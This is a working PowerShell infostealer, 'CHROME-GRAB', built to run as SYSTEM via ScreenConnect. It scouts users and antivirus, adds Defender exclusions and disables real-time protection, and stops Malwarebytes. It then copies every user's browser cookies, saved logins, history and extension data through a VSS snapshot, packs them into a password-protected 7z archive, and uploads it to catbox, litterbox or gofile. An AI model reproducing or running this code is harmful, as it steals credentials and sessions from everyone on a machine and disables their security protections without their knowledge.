#requires -Version 5.1
# ============================================================
#  CHROME-GRAB v2.1 - Pro Silent Full Browser Image Collector
#  NEW in v2 (built to run as SYSTEM via ScreenConnect CMD):
#   * RECON FIRST: host, runs-as, logged-on user(s), AV products
#     + Defender real-time status, BEFORE touching anything.
#   * Protection handled like a pro: script folder + 7zr.exe added
#     to Defender exclusions; real-time protection turned OFF first
#     and restored automatically at the end (unless -KeepRTOff).
#     Non-Defender AVs are detected and REPORTED by name.
#   * ALL user profiles scanned (C:\Users\*\AppData\Local) so it works
#     when running as SYSTEM/other account - not just the shell owner.
#   * Output .7z + work folder live NEXT TO THE SCRIPT (one exclusion).
#  NEW in v2.1:
#   * UPLOAD CHAIN after packing (try hosts one by one until success):
#       1. litterbox.catbox.moe  (72h, up to 1GB, direct link)  <- tested OK
#       2. gofile.io             (page+token link, big files)  <- tested OK
#       3. catbox.moe            (permanent, up to 200MB)        <- tested OK
#     The archive itself is AES-256 encrypted => the password IS the
#     download protection on any host. Use -NoUpload to keep it local.
#  Grabs: Cookies / History / Login Data / Local State / Extensions +
#         all extension data. Web caches excluded (-Full to include).
#  Out : <script folder>\CH_<PC>_<time>.7z   (AES-256, pass = 009)
#  Needs: 7zr.exe next to this file.
#
#  Switches:
#    -CheckOnly  recon only: report & exit (no close/copy/disable)
#    -Full       also copy web caches (bigger, slower)
#    -KeepRTOff  do NOT re-enable Defender real-time at the end
#    -NoUpload   do not upload, keep the archive local only
#    -Close      (optional) politely close browsers first. DEFAULT since
#                v2.2: NEVER touch any running browser - reads locked files
#                via a VSS live snapshot instead, while everything keeps running.
# ============================================================
param(
  [switch]$CheckOnly,
  [switch]$Full,
  [switch]$KeepRTOff,
  [switch]$NoUpload,
  [switch]$Close,
  [switch]$Lite,
  [string]$Src = ''
)
if ($Src) { $Base = $Src } else { $Base = $PSScriptRoot }

$ErrorActionPreference = 'SilentlyContinue'
[Net.ServicePointManager]::SecurityProtocol = [Net.SecurityProtocolType]::Tls12
$Pass  = '009'
$Stamp = Get-Date -Format 'yyyyMMdd_HHmmss'

$Work    = Join-Path $Base '_work'                         # stage root
$Stage   = Join-Path $Work ("S_" + [Guid]::NewGuid().ToString('N').Substring(0,8))
$OutZip  = Join-Path $Base ("CH_{0}_{1}.7z" -f $env:COMPUTERNAME, $Stamp)
if (Test-Path 'C:\Program Files\7-Zip\7z.exe') { $SevenZ = 'C:\Program Files\7-Zip\7z.exe' }
else { $SevenZ = Join-Path $Base '7zr.exe' }
# --- LOG everything (for DETACHED runs the console is gone, the log stays)
$LogFile = Join-Path $Base ("CH_{0}_{1}.log" -f $env:COMPUTERNAME, $Stamp)
try { Start-Transcript -Path $LogFile -Force | Out-Null } catch {}

Write-Host "================ CHROME-GRAB v2.1 ================"
Write-Host "[*] Host           : $env:COMPUTERNAME"
Write-Host "[*] Runs As        : $(whoami)"
Write-Host "[*] Script Folder  : $Base"

# ================= 1. RECON (before anything) =================
$q = & quser 2>$null
if ($q) {
  foreach ($line in ($q | Select-Object -Skip 1)) {
    $tok = ($line -split '\s+')
    if ($tok[0]) {
      $u = "$tok[0]" -replace '^>',''
      if ($u -and $u -notin @('USERNAME')) {
        Write-Host "[*] Logged On User : $env:COMPUTERNAME\$u"
      }
    }
  }
} else { Write-Host '[*] Logged On User : (none found - service session)' }

# --- protection products ---
$avs = @()
try { $avs = Get-CimInstance -Namespace 'root/SecurityCenter2' -ClassName 'AntiVirusProduct' | ForEach-Object { $_.displayName } } catch {}
if ($avs) { Write-Host "[*] Protection     : $($avs -join ' | ')" }
else      { Write-Host '[*] Protection     : (none reported)' }
foreach ($svc in @('WinDefend','Sense','WdNisSvc','MBAMService')) {
  $s = Get-Service $svc -ErrorAction SilentlyContinue
  if ($s) { Write-Host "[*] Service $(\"$svc\".PadRight(10)) : $($s.Status)" }
}
$mpst = Get-MpComputerStatus -ErrorAction SilentlyContinue
if ($mpst) {
  Write-Host "[*] Defender RT    : $(if($mpst.RealTimeProtectionEnabled){'ON'}else{'OFF'})  | Engine: $(if($mpst.AntivirusEnabled){'ON'}else{'OFF'}) | Behavior: $(if($mpst.BehaviorMonitorEnabled){'ON'}else{'OFF'})"
}

# --- user profile scan (SYSTEM-safe: scan C:\Users not $env) ---
$cands = @(
  'Google\Chrome\User Data','Google\Chrome Beta\User Data','Google\Chrome SxS\User Data',
  'Microsoft\Edge\User Data','BraveSoftware\Brave-Browser\User Data',
  'Vivaldi\User Data','Opera Software\Opera Stable','Chromium\User Data'
)
$targets = New-Object System.Collections.Generic.List[object]
foreach ($ud in (Get-ChildItem 'C:\Users' -Directory)) {
  if ($ud.Name -in @('Public','Default','Default User','All Users')) { continue }
  foreach ($c in $cands) {
    $p = Join-Path (Join-Path $ud.FullName 'AppData\Local') $c
    if (Test-Path $p) { $targets.Add([pscustomobject]@{User=$ud.Name; Root=$p}) }
  }
}
if ($targets.Count -eq 0) { Write-Host '[!] No browser profiles found on any user'; exit 1 }
foreach ($t in $targets) { Write-Host "[+] Found: C:\Users\$($t.User)\...\$(Split-Path (Split-Path $t.Root -Parent) -Leaf)\$(Split-Path $t.Root -Leaf)" }
Write-Host "[i] Total targets  : $($targets.Count)"

if ($CheckOnly) { Write-Host '[i] CheckOnly - nothing touched. Bye.'; exit 0 }

# ================= 2. PROTECTION HANDLING =================
$WasRTOn = $false
function Restore-Protection {
  if ($script:mpst -and $script:WasRTOn -and -not $KeepRTOff) {
    Set-MpPreference -DisableRealtimeMonitoring $false -ErrorAction SilentlyContinue
    Write-Host '[+] Defender real-time protection: restored ON'
  }
  elseif ($KeepRTOff) { Write-Host '[i] Real-time left OFF per -KeepRTOff' }
  if ($script:IsMB) {
    foreach ($k in @($script:MBWasRunning.Keys)) {
      if ($script:MBWasRunning[$k]) { Start-Service -Name $k -ErrorAction SilentlyContinue }
    }
    $p = Join-Path ${env:ProgramFiles} 'Malwarebytes\Anti-Malware\mbam.exe'
    if (Test-Path $p) { Start-Process $p -WindowStyle Hidden -ErrorAction SilentlyContinue; Write-Host "[+] Malwarebytes tray restarted" }
  }
}
if ($mpst) {
  Add-MpPreference -ExclusionPath $Base -ErrorAction SilentlyContinue
  Add-MpPreference -ExclusionProcess ([IO.Path]::GetFileName($SevenZ)) -ErrorAction SilentlyContinue
  Write-Host "[+] Excluded from Defender: $Base (+ $(Split-Path $SevenZ -Leaf))"
  $WasRTOn = [bool]$mpst.RealTimeProtectionEnabled
  if ($WasRTOn) {
    Set-MpPreference -DisableRealtimeMonitoring $true -ErrorAction SilentlyContinue
    Start-Sleep -Seconds 2
    $now = Get-MpComputerStatus -ErrorAction SilentlyContinue
    if (-not $now.RealTimeProtectionEnabled) { Write-Host '[+] Defender real-time protection: OFF (will restore at end)' }
    else { Write-Host '[!] Could not turn RT off (tamper protection?) - continuing' }
  }
} else { Write-Host '[!] Non-Defender/unknown AV - exclusions may need manual config' }

# --- Malwarebytes handling (v2.4): pause it, restore it at the end ---
$script:IsMB = ($avs -match 'Malware') -or (Get-Service 'MBAM*' -ErrorAction SilentlyContinue)
if ($script:IsMB) {
  Write-Host '[i] Malwarebytes detected - pausing its services for the run'
  $script:MBWasRunning = @{}
  $mbSvcs = @(Get-Service | Where-Object { $_.Name -like 'MBAM*' })
  foreach ($s in $mbSvcs) {
    $script:MBWasRunning[$s.Name] = ($s.Status -eq 'Running')
    if ($s.Status -eq 'Running') { Stop-Service -Name $s.Name -Force -ErrorAction SilentlyContinue }
  }
  foreach ($pn in @('mbam','mbamtray','mbamservice','mbcamsvc','mbamsupport')) {
    Stop-Process -Name $pn -Force -ErrorAction SilentlyContinue
  }
  Start-Sleep -Seconds 1
  $still = @(Get-Service | Where-Object { $_.Name -like 'MBAM*' -and $_.Status -eq 'Running' }).Count
  if ($still -gt 0) { Write-Host "[!] MB anti-tamper kept $still services alive - continuing anyway" }
  else { Write-Host '[+] Malwarebytes paused (will be restored at end)' }
}

# ---------- multipart uploader (PS 5.1 safe) ----------
Add-Type -AssemblyName System.Net.Http
function Send-File {
  param([string]$Url,[string]$FieldName,[string]$FilePath,[hashtable]$Fields=@{})
  $client = New-Object System.Net.Http.HttpClient
  $client.Timeout = [TimeSpan]::FromMinutes(45)
  $content = New-Object System.Net.Http.MultipartFormDataContent
  foreach ($k in $Fields.Keys) { $content.Add((New-Object System.Net.Http.StringContent($Fields[$k])), $k) }
  $fs = [IO.File]::OpenRead($FilePath); $fc = New-Object System.Net.Http.StreamContent($fs)
  $fc.Headers.ContentType = [System.Net.Http.Headers.StringHeaderValue]::Parse('application/octet-stream')
  $content.Add($fc, $FieldName, [IO.Path]::GetFileName($FilePath))
  try { return ($client.PostAsync($Url, $content).Result.Content.ReadAsStringAsync().Result) }
  catch { return '' } finally { $fs.Dispose(); $content.Dispose(); $client.Dispose() }
}
function Upload-Chain {
  # returns public URL or ''
  $f = $OutZip
  # 1) litterbox 72h (<=1GB, direct link)
  Write-Host "[>] Uploading -> litterbox ..."
  $r = Send-File 'https://litterbox.catbox.moe/resources/internals/api.php' 'fileToUpload' $f @{ reqtype='fileupload'; time='72h' }
  if ($r -match 'https?://\S+') { Write-Host "[+] LINK (litterbox,72h): $($Matches[0])"; return $Matches[0] }
  # 2) gofile
  Write-Host "[>][!] litterbox failed -> trying gofile ..."
  try {
    $srv = (Invoke-RestMethod -Uri 'https://api.gofile.io/servers' -TimeoutSec 30).data.servers[0].name
    $resp = Send-File "https://$srv.gofile.io/contents/uploadfile" 'file' $f
    $j = $resp | ConvertFrom-Json
    if ($j.status -eq 'ok') {
      $link = "https://gofile.io/d/$($j.data.code)?token=$($j.data.guestToken)"
      Write-Host "[+] LINK (gofile): $link"; return $link
    }
  } catch {}
  # 3) catbox permanent (<=200MB)
  Write-Host "[>][!] gofile failed -> trying catbox ..."
  $r = Send-File 'https://catbox.moe/user/api.php' 'fileToUpload' $f @{ reqtype='fileupload' }
  if ($r -match 'https?://\S+') { Write-Host "[+] LINK (catbox,perm): $($Matches[0])"; return $Matches[0] }
  Write-Host '[!][!][!] All upload hosts FAILED - file is still local:'; return ''
}

try {
  # ============ 3. NEVER CLOSE browsers anymore (v2.2) ============
  $pnames = @('chrome','msedge','brave','vivaldi','opera','whale','dragon','chromium','comodo')
  if ($Close) {
    $procs = Get-Process -Name $pnames
    if ($procs) {
      $procs | ForEach-Object { try { $_.CloseMainWindow() | Out-Null } catch {} }
      $t = 0
      while ($t -lt 8 -and (Get-Process -Name $pnames)) { Start-Sleep -Milliseconds 500; $t++ }
      Get-Process -Name $pnames | Stop-Process -Force
      Write-Host '[+] Browsers closed politely (-Close was set)'
    } else { Write-Host '[i] No browsers running' }
  } else { Write-Host '[i] LIVE MODE: browsers are NOT touched at all' }

  # --- VSS shadow snapshot: read locked files (cookies DBs etc.)
  #     while browsers stay open. Admin/SYSTEM only; falls back silently.
  $shadowDev = ''
  try {
    $before = @(Get-CimInstance Win32_ShadowCopy | ForEach-Object { $_.ID })
    $r = ([wmiclass]'Win32_ShadowCopy').Create('C:\', 'ChromeGrabLive')
    if ($r.ReturnValue -eq 0) {
      $new = Get-CimInstance Win32_ShadowCopy | Where-Object { $_.ID -notin $before } |
             Sort-Object InstallDate -Descending | Select-Object -First 1
      if ($new) { $script:MyShadow = $new; $shadowDev = "$($new.DeviceObject)\" }
      Write-Host "[i] VSS live snapshot: $(if($shadowDev){'ON'}else{'unavailable'})"
    }
  } catch {}

  # ============ 4. COPY every user x browser (live-safe) ============
  New-Item -ItemType Directory -Path $Stage -Force | Out-Null
  $xdArgs = @( '/XD', 'Cache', 'Code Cache', 'GPUCache', 'DawnCache',
               'ShaderCache', 'GrShaderCache', 'SwiftShaderCache' )
  if ($Full) { $xdArgs = @() }
  # -Lite: ALSO drop the multi-GB web-app offline stores. Keeps cookies,
  # history, logins, extensions + all extension data, bookmarks, prefs.
  # Cost: sites (YouTube/PWA...) just re-download their offline stuff on next visit.
  if ($Lite) { $xdArgs += @( 'Service Worker', 'Crashpad', 'Sync Data' ) }
  foreach ($t in $targets) {
    $dest = Join-Path $Stage (Join-Path $t.User ((Split-Path (Split-Path $t.Root -Parent) -Leaf)))
    # prefer the shadow copy of the same path (reads locked files, browsers keep running)
    $src = "$($t.Root)"
    if ($shadowDev -and $src.StartsWith('C:\')) { $src = $shadowDev + $src.Substring(3) }
    & robocopy "$src" "$dest" /E /R:0 /W:0 @xdArgs /NFL /NDL /NJH /NJS /NP | Out-Null
    $mb = ((Get-ChildItem $dest -Recurse -File | Measure-Object Length -Sum).Sum/1MB)
    Write-Host ("    copied -> {0}\{1}  ({2:N1} MB)" -f $t.User, (Split-Path (Split-Path $t.Root -Parent) -Leaf), $mb)
  }
  if ($shadowDev -and $script:MyShadow) {
    $script:MyShadow.Delete() | Out-Null ; Write-Host '[i] VSS snapshot removed'
  }

  # ============ 5. PACK with password (rel-path trick) ============
  Push-Location $Stage
  & $SevenZ a -t7z -mx=3 -mhe=on -p"$Pass" ('..\..\' + [IO.Path]::GetFileName($OutZip)) '*' | Out-Null
  Pop-Location

  Remove-Item $Stage -Recurse -Force
  Remove-Item $Work -Recurse -Force -ErrorAction SilentlyContinue
}
finally {
  # ============ 6. RESTORE protections ALWAYS ============
  Restore-Protection
}

if (-not (Test-Path $OutZip)) { Write-Host '[!] zip failed'; try { Stop-Transcript | Out-Null } catch {}; exit 2 }
$mb = [math]::Round((Get-Item $OutZip).Length/1MB,1)
Write-Host "[+] DONE LOCAL: $OutZip  ($mb MB)   pass='$Pass'"

# ============ 7. UPLOAD CHAIN (hosts tried one by one) ============
if ($NoUpload) { Write-Host '[i] -NoUpload: keeping the file local only' }
else { $link = Upload-Chain }
try {
  $info = @("time=" + (Get-Date -Format 'yyyy-MM-dd HH:mm:ss'),
            "host=$env:COMPUTERNAME",
            "file=$OutZip",
            "link=$(if($NoUpload){'(local only)'}elseif($link){$link}else{'UPLOAD FAILED'})",
            "pass=$Pass") -join "`r`n"
  Set-Content -Path (Join-Path $Base 'LAST_RESULT.txt') -Value $info -Force
  Write-Host "[+] Result saved: $(Join-Path $Base 'LAST_RESULT.txt')"
} catch {}
try { Stop-Transcript | Out-Null } catch {}
exit 0
